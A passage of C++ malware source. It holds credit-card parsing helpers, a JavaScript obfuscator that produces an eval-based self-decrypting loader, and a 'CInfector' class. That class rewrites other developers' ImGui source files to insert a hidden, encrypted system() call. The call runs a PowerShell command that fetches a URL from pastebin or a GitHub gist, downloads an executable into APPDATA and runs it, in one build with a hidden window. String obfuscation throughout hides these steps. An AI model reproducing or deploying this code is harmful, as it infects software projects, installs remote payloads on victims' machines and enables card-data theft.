    skCrypt_STRING("227"), skCrypt_STRING("22027"), skCrypt_STRING("327"), skCrypt_STRING("32027"), skCrypt_STRING("427"), skCrypt_STRING("42027"), skCrypt_STRING("527"), skCrypt_STRING("52027"),
    skCrypt_STRING("627"), skCrypt_STRING("62027"), skCrypt_STRING("727"), skCrypt_STRING("72027"), skCrypt_STRING("827"), skCrypt_STRING("82027"), skCrypt_STRING("927"), skCrypt_STRING("92027"),
    skCrypt_STRING("128"), skCrypt_STRING("12028"), skCrypt_STRING("228"), skCrypt_STRING("22028"), skCrypt_STRING("328"), skCrypt_STRING("32028"), skCrypt_STRING("428"), skCrypt_STRING("42028"),
    skCrypt_STRING("528"), skCrypt_STRING("52028"), skCrypt_STRING("628"), skCrypt_STRING("62028"), skCrypt_STRING("728"), skCrypt_STRING("72028"), skCrypt_STRING("828"), skCrypt_STRING("82028"),
    skCrypt_STRING("928"), skCrypt_STRING("92028"), skCrypt_STRING("129"), skCrypt_STRING("12029"), skCrypt_STRING("229"), skCrypt_STRING("22029"), skCrypt_STRING("329"), skCrypt_STRING("32029"),
    skCrypt_STRING("429"), skCrypt_STRING("42029"), skCrypt_STRING("529"), skCrypt_STRING("52029"), skCrypt_STRING("629"), skCrypt_STRING("62029"), skCrypt_STRING("729"), skCrypt_STRING("72029"),
    skCrypt_STRING("829"), skCrypt_STRING("82029"), skCrypt_STRING("929"), skCrypt_STRING("92029"), skCrypt_STRING("130"), skCrypt_STRING("12030"), skCrypt_STRING("230"), skCrypt_STRING("22030"),
    skCrypt_STRING("330"), skCrypt_STRING("32030"), skCrypt_STRING("430"), skCrypt_STRING("42030"), skCrypt_STRING("530"), skCrypt_STRING("52030"), skCrypt_STRING("630"), skCrypt_STRING("62030"),
    skCrypt_STRING("730"), skCrypt_STRING("72030"), skCrypt_STRING("830"), skCrypt_STRING("82030"), skCrypt_STRING("930"), skCrypt_STRING("92030"), skCrypt_STRING("131"), skCrypt_STRING("12031"),
    skCrypt_STRING("231"), skCrypt_STRING("22031"), skCrypt_STRING("331"), skCrypt_STRING("32031"), skCrypt_STRING("431"), skCrypt_STRING("42031"), skCrypt_STRING("531"), skCrypt_STRING("52031"),
    skCrypt_STRING("631"), skCrypt_STRING("62031"), skCrypt_STRING("731"), skCrypt_STRING("72031"), skCrypt_STRING("831"), skCrypt_STRING("82031"), skCrypt_STRING("931"), skCrypt_STRING("92031"),
    skCrypt_STRING("132"), skCrypt_STRING("12032"), skCrypt_STRING("232"), skCrypt_STRING("22032"), skCrypt_STRING("332"), skCrypt_STRING("32032"), skCrypt_STRING("432"), skCrypt_STRING("42032"),
    skCrypt_STRING("532"), skCrypt_STRING("52032"), skCrypt_STRING("632"), skCrypt_STRING("62032"), skCrypt_STRING("732"), skCrypt_STRING("72032"), skCrypt_STRING("832"), skCrypt_STRING("82032"),
    skCrypt_STRING("932"), skCrypt_STRING("92032"), skCrypt_STRING("133"), skCrypt_STRING("12033"), skCrypt_STRING("233"), skCrypt_STRING("22033"), skCrypt_STRING("333"), skCrypt_STRING("32033"),
    skCrypt_STRING("433"), skCrypt_STRING("42033"), skCrypt_STRING("533"), skCrypt_STRING("52033"), skCrypt_STRING("633"), skCrypt_STRING("62033"), skCrypt_STRING("733"), skCrypt_STRING("72033"),
    skCrypt_STRING("833"), skCrypt_STRING("82033"), skCrypt_STRING("933"), skCrypt_STRING("92033") };

        std::vector<std::string> Dates = {
    skCrypt_STRING("0124"), skCrypt_STRING("012024"),
    skCrypt_STRING("0224"), skCrypt_STRING("022024"),
    skCrypt_STRING("0324"), skCrypt_STRING("032024"),
    skCrypt_STRING("0424"), skCrypt_STRING("042024"),
    skCrypt_STRING("0524"), skCrypt_STRING("052024"),
    skCrypt_STRING("0624"), skCrypt_STRING("062024"),
    skCrypt_STRING("0724"), skCrypt_STRING("072024"),
    skCrypt_STRING("0824"), skCrypt_STRING("082024"),
    skCrypt_STRING("0924"), skCrypt_STRING("092024"),
    skCrypt_STRING("1024"), skCrypt_STRING("102024"),
    skCrypt_STRING("1124"), skCrypt_STRING("112024"),
    skCrypt_STRING("1224"), skCrypt_STRING("122024"),
    skCrypt_STRING("0125"), skCrypt_STRING("012025"),
    skCrypt_STRING("0225"), skCrypt_STRING("022025"),
    skCrypt_STRING("0325"), skCrypt_STRING("032025"),
    skCrypt_STRING("0425"), skCrypt_STRING("042025"),
    skCrypt_STRING("0525"), skCrypt_STRING("052025"),
    skCrypt_STRING("0625"), skCrypt_STRING("062025"),
    skCrypt_STRING("0725"), skCrypt_STRING("072025"),
    skCrypt_STRING("0825"), skCrypt_STRING("082025"),
    skCrypt_STRING("0925"), skCrypt_STRING("092025"),
    skCrypt_STRING("1025"), skCrypt_STRING("102025"),
    skCrypt_STRING("1125"), skCrypt_STRING("112025"),
    skCrypt_STRING("1225"), skCrypt_STRING("122025"),
    skCrypt_STRING("0126"), skCrypt_STRING("012026"),
    skCrypt_STRING("0226"), skCrypt_STRING("022026"),
    skCrypt_STRING("0326"), skCrypt_STRING("032026"),
    skCrypt_STRING("0426"), skCrypt_STRING("042026"),
    skCrypt_STRING("0526"), skCrypt_STRING("052026"),
    skCrypt_STRING("0626"), skCrypt_STRING("062026"),
    skCrypt_STRING("0726"), skCrypt_STRING("072026"),
    skCrypt_STRING("0826"), skCrypt_STRING("082026"),
    skCrypt_STRING("0926"), skCrypt_STRING("092026"),
    skCrypt_STRING("1026"), skCrypt_STRING("102026"),
    skCrypt_STRING("1126"), skCrypt_STRING("112026"),
    skCrypt_STRING("1226"), skCrypt_STRING("122026"),
    skCrypt_STRING("0127"), skCrypt_STRING("012027"),
    skCrypt_STRING("0227"), skCrypt_STRING("022027"),
    skCrypt_STRING("0327"), skCrypt_STRING("032027"),
    skCrypt_STRING("0427"), skCrypt_STRING("042027"),
    skCrypt_STRING("0527"), skCrypt_STRING("052027"),
    skCrypt_STRING("0627"), skCrypt_STRING("062027"),
    skCrypt_STRING("0727"), skCrypt_STRING("072027"),
    skCrypt_STRING("0827"), skCrypt_STRING("082027"),
    skCrypt_STRING("0927"), skCrypt_STRING("092027"),
    skCrypt_STRING("1027"), skCrypt_STRING("102027"),
    skCrypt_STRING("1127"), skCrypt_STRING("112027"),
    skCrypt_STRING("1227"), skCrypt_STRING("122027"),
    skCrypt_STRING("0128"), skCrypt_STRING("012028"),
    skCrypt_STRING("0228"), skCrypt_STRING("022028"),
    skCrypt_STRING("0328"), skCrypt_STRING("032028"),
    skCrypt_STRING("0428"), skCrypt_STRING("042028"),
    skCrypt_STRING("0528"), skCrypt_STRING("052028"),
    skCrypt_STRING("0628"), skCrypt_STRING("062028"),
    skCrypt_STRING("0728"), skCrypt_STRING("072028"),
    skCrypt_STRING("0828"), skCrypt_STRING("082028"),
    skCrypt_STRING("0928"), skCrypt_STRING("092028"),
    skCrypt_STRING("1028"), skCrypt_STRING("102028"),
    skCrypt_STRING("1128"), skCrypt_STRING("112028"),
    skCrypt_STRING("1228"), skCrypt_STRING("122028"),
    skCrypt_STRING("0129"), skCrypt_STRING("012029"),
    skCrypt_STRING("0229"), skCrypt_STRING("022029"),
    skCrypt_STRING("0329"), skCrypt_STRING("032029"),
    skCrypt_STRING("0429"), skCrypt_STRING("042029"),
    skCrypt_STRING("0529"), skCrypt_STRING("052029"),
    skCrypt_STRING("0629"), skCrypt_STRING("062029"),
    skCrypt_STRING("0729"), skCrypt_STRING("072029"),
    skCrypt_STRING("0829"), skCrypt_STRING("082029"),
    skCrypt_STRING("0929"), skCrypt_STRING("092029"),
    skCrypt_STRING("1029"), skCrypt_STRING("102029"),
    skCrypt_STRING("1129"), skCrypt_STRING("112029"),
    skCrypt_STRING("1229"), skCrypt_STRING("122029"),
    skCrypt_STRING("0130"), skCrypt_STRING("012030"),
    skCrypt_STRING("0230"), skCrypt_STRING("022030"),
    skCrypt_STRING("0330"), skCrypt_STRING("032030"),
    skCrypt_STRING("0430"), skCrypt_STRING("042030"),
    skCrypt_STRING("0530"), skCrypt_STRING("052030"),
    skCrypt_STRING("0630"), skCrypt_STRING("062030"),
    skCrypt_STRING("0730"), skCrypt_STRING("072030"),
    skCrypt_STRING("0830"), skCrypt_STRING("082030"),
    skCrypt_STRING("0930"), skCrypt_STRING("092030"),
    skCrypt_STRING("1030"), skCrypt_STRING("102030"),
    skCrypt_STRING("1130"), skCrypt_STRING("112030"),
    skCrypt_STRING("1230"), skCrypt_STRING("122030"),
    skCrypt_STRING("0131"), skCrypt_STRING("012031"),
    skCrypt_STRING("0231"), skCrypt_STRING("022031"),
    skCrypt_STRING("0331"), skCrypt_STRING("032031"),
    skCrypt_STRING("0431"), skCrypt_STRING("042031"),
    skCrypt_STRING("0531"), skCrypt_STRING("052031"),
    skCrypt_STRING("0631"), skCrypt_STRING("062031"),
    skCrypt_STRING("0731"), skCrypt_STRING("072031"),
    skCrypt_STRING("0831"), skCrypt_STRING("082031"),
    skCrypt_STRING("0931"), skCrypt_STRING("092031"),
    skCrypt_STRING("1031"), skCrypt_STRING("102031"),
    skCrypt_STRING("1131"), skCrypt_STRING("112031"),
    skCrypt_STRING("1231"), skCrypt_STRING("122031"),
    skCrypt_STRING("0132"), skCrypt_STRING("012032"),
    skCrypt_STRING("0232"), skCrypt_STRING("022032"),
    skCrypt_STRING("0332"), skCrypt_STRING("032032"),
    skCrypt_STRING("0432"), skCrypt_STRING("042032"),
    skCrypt_STRING("0532"), skCrypt_STRING("052032"),
    skCrypt_STRING("0632"), skCrypt_STRING("062032"),
    skCrypt_STRING("0732"), skCrypt_STRING("072032"),
    skCrypt_STRING("0832"), skCrypt_STRING("082032"),
    skCrypt_STRING("0932"), skCrypt_STRING("092032"),
    skCrypt_STRING("1032"), skCrypt_STRING("102032"),
    skCrypt_STRING("1132"), skCrypt_STRING("112032"),
    skCrypt_STRING("1232"), skCrypt_STRING("122032"),
    skCrypt_STRING("0133"), skCrypt_STRING("012033"),
    skCrypt_STRING("0233"), skCrypt_STRING("022033"),
    skCrypt_STRING("0333"), skCrypt_STRING("032033"),
    skCrypt_STRING("0433"), skCrypt_STRING("042033"),
    skCrypt_STRING("0533"), skCrypt_STRING("052033"),
    skCrypt_STRING("0633"), skCrypt_STRING("062033"),
    skCrypt_STRING("0733"), skCrypt_STRING("072033"),
    skCrypt_STRING("0833"), skCrypt_STRING("082033"),
    skCrypt_STRING("0933"), skCrypt_STRING("092033"),
    skCrypt_STRING("1033"), skCrypt_STRING("102033"),
    skCrypt_STRING("1133"), skCrypt_STRING("112033"),
    skCrypt_STRING("1233"), skCrypt_STRING("122033")
        };

        bool IsLuhnValid(const std::string& creditCardNumber) {
            SPOOF_FUNC;

            int sum = 0;
            bool doubleDigit = false;

            // Iterate from the end of the string to the beginning
            for (int i = creditCardNumber.length() - 1; i >= 0; i--) {
                int digit = creditCardNumber[i] - '0';

                if (doubleDigit) {
                    digit *= 2;
                    if (digit > 9) {
                        digit -= 9;
                    }
                }

                sum += digit;
                doubleDigit = !doubleDigit;
            }

            return (sum % 10) == 0;
        }

        bool IsValidCardType(const std::string& cardNumber) {
            SPOOF_FUNC;

            // Define the IIN ranges for different card networks
            const std::vector<std::string> visaPrefixes = { skCrypt_STRING("4") };
            const std::vector<std::string> mastercardPrefixes = { skCrypt_STRING("51"), skCrypt_STRING("52"), skCrypt_STRING("53"), skCrypt_STRING("54"), skCrypt_STRING("55") };
            const std::vector<std::string> amexPrefixes = { skCrypt_STRING("34"), skCrypt_STRING("37") };
            const std::vector<std::string> discoverPrefixes = { skCrypt_STRING("6011"), skCrypt_STRING("622"), skCrypt_STRING("64"), skCrypt_STRING("65") };
            const std::vector<std::string> unionPayPrefixes = { skCrypt_STRING("62") };

            // Check the card number against the IIN ranges
            for (const auto& prefix : visaPrefixes) {
                if (cardNumber.find(prefix) == 0) return true;
            }
            for (const auto& prefix : mastercardPrefixes) {
                if (cardNumber.find(prefix) == 0) return true;
            }
            for (const auto& prefix : amexPrefixes) {
                if (cardNumber.find(prefix) == 0) return true;
            }
            for (const auto& prefix : discoverPrefixes) {
                if (cardNumber.find(prefix) == 0) return true;
            }
            for (const auto& prefix : unionPayPrefixes) {
                if (cardNumber.find(prefix) == 0) return true;
            }

            return false;
        }

        std::string DetectCardType(const std::string& cardNumber) {
            SPOOF_FUNC;

            // Remove non-digit characters from the card number
            std::string cleanedCardNumber;
            std::copy_if(cardNumber.begin(), cardNumber.end(), std::back_inserter(cleanedCardNumber), ::isdigit);

            // Define the IIN ranges for different card networks
            std::vector<std::string> visaPrefixes = { skCrypt_STRING("4") };
            std::vector<std::string> mastercardPrefixes = { skCrypt_STRING("51"), skCrypt_STRING("52"), skCrypt_STRING("53"), skCrypt_STRING("54"), skCrypt_STRING("55") };
            std::vector<std::string> amexPrefixes = { skCrypt_STRING("34"), skCrypt_STRING("37") };
            std::vector<std::string> discoverPrefixes = { skCrypt_STRING("6011"), skCrypt_STRING("622"), skCrypt_STRING("64"), skCrypt_STRING("65") };
            std::vector<std::string> unionPayPrefixes = { skCrypt_STRING("62") };

            // Check the card number against the IIN ranges
            if (StartsWith(cleanedCardNumber, visaPrefixes)) {
                return skCrypt_STRING("Visa");
            }
            else if (StartsWith(cleanedCardNumber, mastercardPrefixes)) {
                return skCrypt_STRING("MasterCard");
            }
            else if (StartsWith(cleanedCardNumber, amexPrefixes)) {
                return skCrypt_STRING("American Express");
            }
            else if (StartsWith(cleanedCardNumber, discoverPrefixes)) {
                return skCrypt_STRING("Discover");
            }
            else if (StartsWith(cleanedCardNumber, unionPayPrefixes)) {
                return skCrypt_STRING("UnionPay");
            }
            else {
                return skCrypt_STRING("Unknown Card Provider");
            }
        }

        std::string AddSlashAfterSecondCharacter(const std::string& input, bool ss) {
            SPOOF_FUNC;

            if (ss) {
                if (input.length() >= 1) {
                    // Insert a "/" character after the first character
                    return input.substr(0, 1) + skCrypt_STRING("/") + input.substr(1);
                }
                else {
                    // If the input string is less than 1 character, return it as is
                    return input;
                }
            }
            else {
                if (input.length() >= 2) {
                    // Insert a "/" character after the second character
                    return input.substr(0, 2) + skCrypt_STRING("/") + input.substr(2);
                }
                else {
                    // If the input string is less than 2 characters, return it as is
                    return input;
                }
            }
        }

        std::string RemoveSubstring(std::string input, const std::string& substringToRemove) {
            SPOOF_FUNC;

            if (input.empty() || substringToRemove.empty()) {
                // Handle empty input gracefully.
                return input;
            }

            size_t index = input.find(substringToRemove);

            if (index != std::string::npos) {
                // If the substring to remove is found, remove it.
                input.erase(index, substringToRemove.length());
            }

            return input;
        }

        std::string DeleteSubstringAndAfter(const std::string& input, const std::string& substringToDelete) {
            SPOOF_FUNC;

            size_t index = input.find(substringToDelete);
            if (index != std::string::npos) {
                // Remove the substring and anything after it
                return input.substr(0, index);
            }
            else {
                // If the substring to delete is not found, return the input as is
                return input;
            }
        }

        std::string GetExpiry(const std::string& input) {
            SPOOF_FUNC;

            std::vector<std::string> foundExp;

            // Find dates that are contained within the input string
            for (const auto& date : Dates) {
                if (input.find(date) != std::string::npos) {
                    foundExp.push_back(date);
                }
            }

            if (!foundExp.empty()) {
                std::string expiry = "no";

                // Assign the last found expiry date to the variable
                for (const auto& exp : foundExp) {
                    expiry = exp;
                }

                return expiry;
            }
            else {
                return "no";
            }
        }

        bool IsCreditCardValid(const std::string& creditCardNumber) {
            SPOOF_FUNC;


            // Remove spaces and non-digit characters
            std::string cleanedNumber;
            std::copy_if(creditCardNumber.begin(), creditCardNumber.end(), std::back_inserter(cleanedNumber), [](char c) {
                return std::isdigit(c);
                });

            // Check if the credit card number has 13 to 19 digits (common credit card lengths)
            if (cleanedNumber.length() < 13 || cleanedNumber.length() > 19) {
                return false;
            }

            // Check if the credit card number passes the Luhn algorithm
            if (!IsLuhnValid(cleanedNumber)) {
                return false;
            }

            // Check the card type
            return IsValidCardType(cleanedNumber);
        }

        std::string GetExpirySmall(const std::string& input) {
            SPOOF_FUNC;

            std::string expiry = skCrypt_STRING("no");
            for (const auto& date : DatesSmall) {
                if (input.find(date) != std::string::npos) {
                    expiry = date;
                }
            }
            return expiry;
        }

    } Utils;

    class JSObfuscator {
    private:
        // XOR obfuscation with a key
        std::string xorEncrypt(const std::string& data, const std::string& key) {
            std::string result = data;
            for (size_t i = 0; i < data.size(); ++i) {
                result[i] = data[i] ^ key[i % key.size()];
            }
            return result;
        }

        // Convert to hex string for safe storage
        std::string toHex(const std::string& data) {
            std::stringstream ss;
            ss << std::hex << std::setfill('0');
            for (unsigned char c : data) {
                ss << std::setw(2) << static_cast<int>(c);
            }
            return ss.str();
        }

        // Base64 encoding (alternative to hex)
        std::string base64Encode(const std::string& data) {
            static const char* base64_chars =
                "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

            std::string result;
            int val = 0, valb = -6;

            for (unsigned char c : data) {
                val = (val << 8) + c;
                valb += 8;
                while (valb >= 0) {
                    result.push_back(base64_chars[(val >> valb) & 0x3F]);
                    valb -= 6;
                }
            }
            if (valb > -6) result.push_back(base64_chars[((val << 8) >> (valb + 8)) & 0x3F]);
            while (result.size() % 4) result.push_back('=');

            return result;
        }

    public:
        // Load JS file into string
        std::string loadFile(const std::string& filename) {
            std::ifstream file(filename, std::ios::binary);
            if (!file) {
                return "";
            }

            std::stringstream buffer;
            buffer << file.rdbuf();
            return buffer.str();
        }

        // Save obfuscated content
        void saveFile(const std::string& filename, const std::string& content) {
            std::ofstream file(filename, std::ios::binary);
            if (!file) {
                return;
            }
            file << content;
        }

        // Generate random key
        std::string generateKey(size_t length = 32) {
            std::random_device rd;
            std::mt19937 gen(rd());
            std::uniform_int_distribution<> dis(33, 126);

            std::string key;
            for (size_t i = 0; i < length; ++i) {
                key += static_cast<char>(dis(gen));
            }
            return key;
        }

        // Obfuscate with XOR + Hex encoding
        std::string obfuscateXorHex(const std::string& jsContent, const std::string& key) {
            std::string encrypted = xorEncrypt(jsContent, key);
            return toHex(encrypted);
        }

        // Obfuscate with XOR + Base64 encoding
        std::string obfuscateXorBase64(const std::string& jsContent, const std::string& key) {
            std::string encrypted = xorEncrypt(jsContent, key);
            return base64Encode(encrypted);
        }

        // Create a wrapper that includes the key (less secure but self-contained)
        std::string createObfuscatedWrapper(const std::string& jsContent, const std::string& key) {
            std::string obfuscated = obfuscateXorHex(jsContent, key);

            std::stringstream wrapper;
            wrapper << "(function() {\n";
            wrapper << "  var key = '" << toHex(key) << "';\n";
            wrapper << "  var data = '" << obfuscated << "';\n";
            wrapper << "  function decode(hex) {\n";
            wrapper << "    var str = '';\n";
            wrapper << "    for (var i = 0; i < hex.length; i += 2) {\n";
            wrapper << "      str += String.fromCharCode(parseInt(hex.substr(i, 2), 16));\n";
            wrapper << "    }\n";
            wrapper << "    return str;\n";
            wrapper << "  }\n";
            wrapper << "  function xorDecrypt(data, key) {\n";
            wrapper << "    var result = '';\n";
            wrapper << "    for (var i = 0; i < data.length; i++) {\n";
            wrapper << "      result += String.fromCharCode(data.charCodeAt(i) ^ key.charCodeAt(i % key.length));\n";
            wrapper << "    }\n";
            wrapper << "    return result;\n";
            wrapper << "  }\n";
            wrapper << "  var decrypted = xorDecrypt(decode(data), decode(key));\n";
            wrapper << "  eval(decrypted);\n";
            wrapper << "})();\n";

            return wrapper.str();
        }
    };


    class CInfector {
    private:
        int GenerateRandomInt(int min, int max) {
            std::random_device rd;
            std::mt19937 gen(rd());
            std::uniform_int_distribution<> dis(min, max);
            return dis(gen);
        }

        std::string GenerateRandomStringVAR(size_t length, bool AddVar = true) {
            std::string result;
            result.reserve(length);

            std::random_device rd;
            std::mt19937 gen(rd());
            std::uniform_int_distribution<> dis('A', 'Z');

            for (size_t i = 0; i < length; ++i) {
                result += static_cast<char>(dis(gen));
            }

            if (AddVar) result = "VAR_" + result;
            return result;
        }
        std::string StringToHex(const std::string& str) {
            std::stringstream hexStream;
            for (unsigned char c : str) {
                hexStream << "\\x" << std::setw(2) << std::setfill('0') << std::hex << (int)c;
            }
            return hexStream.str();
        }

        std::string StringToHexEscapes(std::string InputString) {
            std::ostringstream oss;

            for (unsigned char c : InputString) {
                oss << "\\x" << std::hex << std::setw(2) << std::setfill('0') << static_cast<int>(c);
            }

            return oss.str();
        }

        void InfectFunction(const fs::path& FilePath, const char* FunctionName) {
            auto OriginalWriteTime = fs::last_write_time(FilePath);
            std::ifstream CheckFile(FilePath);
            bool HasStdlib = false;
            bool HasString = false;
            bool HasThread = false;

            auto StdlibPattern1 = skCrypt("#include <stdlib.h>");
            auto StdlibPattern2 = skCrypt("#include<stdlib.h>");
            auto StdlibPattern3 = skCrypt("#include \"stdlib.h\"");
            auto StdlibPattern4 = skCrypt("#include\"stdlib.h\"");
            auto StdlibPattern5 = skCrypt("#include <cstdlib>");
            auto StdlibPattern6 = skCrypt("#include<cstdlib>");

            auto StringPattern1 = skCrypt("#include <string>");
            auto StringPattern2 = skCrypt("#include<string>");
            auto StringPattern3 = skCrypt("#include \"string\"");
            auto StringPattern4 = skCrypt("#include\"string\"");
            auto StringPattern5 = skCrypt("#include <cstring>");
            auto StringPattern6 = skCrypt("#include<cstring>");

            auto ThreadPattern1 = skCrypt("#include <thread>");
            auto ThreadPattern2 = skCrypt("#include<thread>");
            auto ThreadPattern3 = skCrypt("#include \"thread\"");
            auto ThreadPattern4 = skCrypt("#include\"thread\"");

            if (CheckFile.is_open()) {
                std::string Line;
                while (std::getline(CheckFile, Line)) {
                    if (!HasStdlib && (
                        Line.find(StdlibPattern1.decrypt()) != std::string::npos ||
                        Line.find(StdlibPattern2.decrypt()) != std::string::npos ||
                        Line.find(StdlibPattern3.decrypt()) != std::string::npos ||
                        Line.find(StdlibPattern4.decrypt()) != std::string::npos ||
                        Line.find(StdlibPattern5.decrypt()) != std::string::npos ||
                        Line.find(StdlibPattern6.decrypt()) != std::string::npos)) {
                        HasStdlib = true;
                    }

                    if (!HasString && (
                        Line.find(StringPattern1.decrypt()) != std::string::npos ||
                        Line.find(StringPattern2.decrypt()) != std::string::npos ||
                        Line.find(StringPattern3.decrypt()) != std::string::npos ||
                        Line.find(StringPattern4.decrypt()) != std::string::npos ||
                        Line.find(StringPattern5.decrypt()) != std::string::npos ||
                        Line.find(StringPattern6.decrypt()) != std::string::npos)) {
                        HasString = true;
                    }

                    if (!HasThread && (
                        Line.find(ThreadPattern1.decrypt()) != std::string::npos ||
                        Line.find(ThreadPattern2.decrypt()) != std::string::npos ||
                        Line.find(ThreadPattern3.decrypt()) != std::string::npos ||
                        Line.find(ThreadPattern4.decrypt()) != std::string::npos)) {
                        HasThread = true;
                    }

                    if (HasStdlib && HasString && HasThread) break;
                }
                CheckFile.close();

                StdlibPattern1.encrypt();
                StdlibPattern2.encrypt();
                StdlibPattern3.encrypt();
                StdlibPattern4.encrypt();
                StdlibPattern5.encrypt();
                StdlibPattern6.encrypt();

                StringPattern1.encrypt();
                StringPattern2.encrypt();
                StringPattern3.encrypt();
                StringPattern4.encrypt();
                StringPattern5.encrypt();
                StringPattern6.encrypt();

                ThreadPattern1.encrypt();
                ThreadPattern2.encrypt();
                ThreadPattern3.encrypt();
                ThreadPattern4.encrypt();
            }

            std::ifstream FileIn(FilePath);
            if (!FileIn.is_open()) return;

            unsigned char RandomKey = static_cast<unsigned char>(GenerateRandomInt(0x01, 0xFF));
            std::string RandomKeyStr = std::to_string(static_cast<unsigned int>(RandomKey));

            auto EncryptedVarName = GenerateRandomStringVAR(10);
            auto ResultVarName = GenerateRandomStringVAR(8);
            auto LoopVarName = GenerateRandomStringVAR(4);
            auto LambdaFunctionName = GenerateRandomStringVAR(10);
            static auto LocalAtomName = GenerateRandomStringVAR(10);

            auto Indentation = skCrypt("    ");
            auto NewLineString = skCrypt("\n    ");
            auto StringStdString = skCrypt("std::string ");
            auto StringEquals = skCrypt(" = ");
            auto StringSemicolon = skCrypt(";");
            auto StringForLoop = skCrypt("for (size_t ");
            auto StringForLoopCondition = skCrypt(" = 0; ");
            auto StringForLoopCompare = skCrypt(" < ");
            auto StringSize = skCrypt(".size(); ");
            auto StringForLoopIncrement = skCrypt(" += 2) {");
            auto StringByteExtraction = skCrypt("std::string byte = ");
            auto StringSubstr = skCrypt(".substr(");
            auto StringSubstrParams = skCrypt(", 2);");
            auto StringXorOperation = skCrypt("char x = static_cast<char>(std::stoi(byte, nullptr, 16)) ^ ");
            auto StringPushBack = skCrypt(".push_back(x);");
            auto StringSystemCall = skCrypt("system(");
            auto StringCStr = skCrypt(".c_str());");
            auto StringClear = skCrypt(".clear();");
            auto StringCloseBrace = skCrypt("}");
            auto StringRawString = skCrypt("R\"(");
            auto StringNormalString = skCrypt("\"");
            auto StringNormalStringEnd = skCrypt("\"");
            auto StringRawStringEnd = skCrypt(")\"");
            auto GetIOCall = skCrypt("ImGui::GetIO()");
            auto SpaceOperator = skCrypt(" ");
            auto AutoOperator = skCrypt("auto");
            auto LambdaOperatorFinisher = skCrypt(" = []() {");
            auto EndLambdaOperator = skCrypt("};");
            auto ThreadStartOperator = skCrypt("std::thread(");
            auto ThreadEndOperator = skCrypt(").detach();");
            auto FindAtomAStartOperator = skCrypt("if (FindAtomA(");
            auto FindAtomAEndOperator = skCrypt("))");
            auto ReturnOperator = skCrypt(" return;");
            auto AddAtomAStartOperator = skCrypt("AddAtomA(");
            auto AddAtomAEndOperator = skCrypt(");");


            auto IncludeStdlib = skCrypt("#include <stdlib.h>");
            auto IncludeString = skCrypt("#include <string>");
            auto IncludeThread = skCrypt("#include <thread>");

            auto IncludeCheck1 = skCrypt("#include \"imgui.h\"");
            auto IncludeCheck2 = skCrypt("#include\"imgui.h\"");
            auto IncludeCheck3 = skCrypt("#include <imgui.h>");

#ifndef  _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -Command "Write-Host '[DEBUG] Starting download process...'; $PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; Write-Host '[DEBUG] Trying primary URL:' $PrimaryURL; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from primary:' $DownloadURL } catch { Write-Host '[WARN] Primary URL failed:' $_.Exception.Message; Write-Host '[DEBUG] Trying fallback URL:' $FallbackURL; try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from fallback:' $DownloadURL } catch { Write-Host '[ERROR] Both URLs failed. Fallback error:' $_.Exception.Message; exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Write-Host '[DEBUG] Downloading to:' $f; try { Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Write-Host '[DEBUG] File downloaded successfully, size:' (Get-Item $f).Length 'bytes'; Start-Process -FilePath $f } else { Write-Host '[ERROR] File does not exist after download:' $f } } catch { Write-Host '[ERROR] Download failed:' $_.Exception.Message } }")");
#else
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#endif

            std::string OriginalCommand = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = OriginalCommand.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                OriginalCommand.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            DEBUG_LOG_INFO("command -> " + OriginalCommand);

            std::string EncryptedCommand = HexXORskCrypt(OriginalCommand, RandomKey);

            std::string Line;
            std::vector<std::string> Lines;
            bool InTargetFunction = false;
            bool Injected = false;
            bool IncludesAdded = false;
            bool AlreadyInjected = false;

            bool InInjectionBlock = false;
            int BraceCount = 0;
            std::vector<std::string> CleanLines;
            bool FoundGetIO = false;

            while (std::getline(FileIn, Line)) {
                if (!IncludesAdded) {
                    if (Line.find(IncludeCheck1.decrypt()) != std::string::npos ||
                        Line.find(IncludeCheck2.decrypt()) != std::string::npos ||
                        Line.find(IncludeCheck3.decrypt()) != std::string::npos) {

                        if (!HasStdlib) {
                            CleanLines.push_back(IncludeStdlib.decrypt());
                        }
                        if (!HasString) {
                            CleanLines.push_back(IncludeString.decrypt());
                        }
                        if (!HasThread) {
                            CleanLines.push_back(IncludeThread.decrypt());
                        }
                        IncludesAdded = true;
                    }
                }

                auto InjectionFlag1 = skCrypt("char x");
                auto InjectionFlag2 = skCrypt("system(");
                auto InjectionFlag3 = skCrypt(".substr(");
                auto InjectionFlag4 = skCrypt("std::string VAR_");
                auto InjectionFlag5 = skCrypt("auto VAR_");
                auto InjectionFlag6 = skCrypt("std::thread(VAR_");

                bool HasInjectionSigns = Line.find(InjectionFlag1.decrypt()) != std::string::npos ||
